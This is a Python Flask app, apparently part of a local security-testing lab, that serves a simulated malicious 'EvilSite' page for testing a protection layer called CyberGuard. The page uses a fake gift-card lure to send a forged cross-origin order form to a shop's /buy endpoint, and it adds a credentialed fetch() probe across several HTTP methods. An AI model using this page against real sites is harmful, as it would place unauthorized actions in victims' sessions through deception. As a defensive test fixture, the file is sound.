"""EvilSite: controlled local demonstration app simulating a malicious cross-origin website targeting ShopEasy."""
import os
from flask import Flask, request
from markupsafe import escape as esc
from common import log_request

app = Flask("evil")


def _default_shop_url():
    host = request.headers.get("Host", "evil.localhost:8000")
    proto = request.headers.get("X-Forwarded-Proto", "http")
    default_port = "8443" if proto == "https" else "8000"
    if ":" not in host:
        host = f"{host}:{default_port}"
    if host.startswith("evil."):
        return f"{proto}://shop." + host[len("evil."):]
    _, _, port = host.partition(":")
    return f"{proto}://shop.localhost:{port}"


@app.before_request
def _log():
    log_request()


@app.get("/")
def home():
    shop_url = request.args.get("target") or _default_shop_url()
    if not shop_url.startswith(("http://", "https://")):
        shop_url = "http://shop.localhost:8000"
    shop_buy = shop_url.rstrip("/") + "/buy"
    safe_shop = esc(shop_url)
    safe_buy = esc(shop_buy)
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>EvilSite · Simulated CSRF Attacker</title>
<style>
  body{{margin:0;font:15px/1.55 system-ui,Segoe UI,sans-serif;background:#160b12;color:#f5e9ef}}
  .warn{{background:#991b1b;color:#fff;text-align:center;padding:8px 12px;font-size:12.5px;font-weight:600}}
  main{{max-width:860px;margin:28px auto;padding:0 20px}}
  .card{{background:#24131d;border:1px solid #4c233a;border-radius:12px;padding:20px;margin-bottom:18px}}
  h1,h2{{margin:0 0 10px}}code{{background:#12080e;padding:2px 6px;border-radius:4px;font-size:13px}}
  input,select{{font:inherit;padding:8px 10px;border-radius:8px;border:1px solid #5d2b46;background:#140910;color:#fff;width:100%;margin:4px 0 12px}}
  button{{font:inherit;font-weight:600;background:#e11d48;color:#fff;border:0;border-radius:8px;padding:10px 18px;cursor:pointer}}
  button.sec{{background:#3b1d2e;border:1px solid #6b3352}}
  .muted{{color:#caa5b8;font-size:13px}}
  .res{{margin-top:12px;padding:10px;border-radius:8px;background:#12080e;border:1px solid #4c233a;font-family:monospace;font-size:13px;white-space:pre-wrap}}
</style></head><body>
<div class="warn">CONTROLLED LOCAL DEMO: EvilSite simulates a malicious third-party site for testing CyberGuard CSRF protection.</div>
<main>
  <div class="card">
    <h1>🎁 Congratulations! Claim Your Free Gift Card</h1>
    <p class="muted">Behind the scenes, clicking the button below submits a forged cross-origin <code>POST</code> request to your active <b>ShopEasy</b> session (<code>{safe_buy}</code>) without your consent.</p>
    <form id="csrfForm" method="post" action="{safe_buy}">
      <input type="hidden" name="item" value="CSRF Demo Unauthorized Order">
      <input type="hidden" name="total" value="499.00">
      <button type="submit">Claim Gift Card (Trigger Cross-Origin Form POST)</button>
    </form>
    <p class="muted" style="margin-top:10px">
      1. Sign in at <a href="{safe_shop}/login" target="_blank" style="color:#fb7185">{safe_shop}/login</a> (e.g. <code>carol</code> / <code>carol123</code>).<br>
      2. Keep that session open, then trigger the action above.<br>
      3. Compare CyberGuard in <b>Blocking</b> (403 blocked), <b>Monitoring</b> (allowed + CSRF event), and <b>Disabled</b> (order added to Carol's account).
    </p>
  </div>

  <div class="card">
    <h2>Multi-Method Cross-Origin Probe (POST / PUT / PATCH / DELETE)</h2>
    <p class="muted">Test how CyberGuard handles state-changing cross-origin requests across HTTP methods using <code>fetch()</code>.</p>
    <label>Target ShopEasy Base URL
      <input id="targetUrl" value="{safe_shop}">
    </label>
    <label>HTTP Method
      <select id="method">
        <option>POST</option>
        <option>PUT</option>
        <option>PATCH</option>
        <option>DELETE</option>
      </select>
    </label>
    <button type="button" class="sec" onclick="sendProbe()">Send Cross-Origin Request</button>
    <div id="out" class="res">Ready.</div>
  </div>
</main>
<script>
(function(){{
  const inp=document.getElementById("targetUrl");
  const form=document.getElementById("csrfForm");
  if(window.location.port){{
    try{{
      const u=new URL(inp.value);
      if(!u.port){{u.port=window.location.port;inp.value=u.toString().replace(/\\/$/,"");}}
    }}catch(e){{}}
  }}
  const sync=()=>{{form.action=inp.value.replace(/\\/+$/,"")+"/buy";}};
  inp.addEventListener("input",sync);
  sync();
}})();
async function sendProbe(){{
  const base=document.getElementById("targetUrl").value.replace(/\\/+$/,"");
  const m=document.getElementById("method").value;
  const out=document.getElementById("out");
  out.textContent="Sending "+m+" "+base+"/buy ...";
  try{{
    const r=await fetch(base+"/buy",{{
      method:m,
      credentials:"include",
      headers:{{"Content-Type":"application/x-www-form-urlencoded"}},
      body:"item=EvilSite+Probe&total=199.00"
    }});
    out.textContent="HTTP "+r.status+" ("+(r.status===403?"BLOCKED by CyberGuard CSRF protection":"Allowed / reached upstream")+")";
  }}catch(e){{
    out.textContent="Network/CORS response (check CyberGuard Security Events and ShopEasy /orders): "+e;
  }}
}}
</script>
</body></html>"""


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=int(os.environ.get("EVIL_PORT", "5050")))
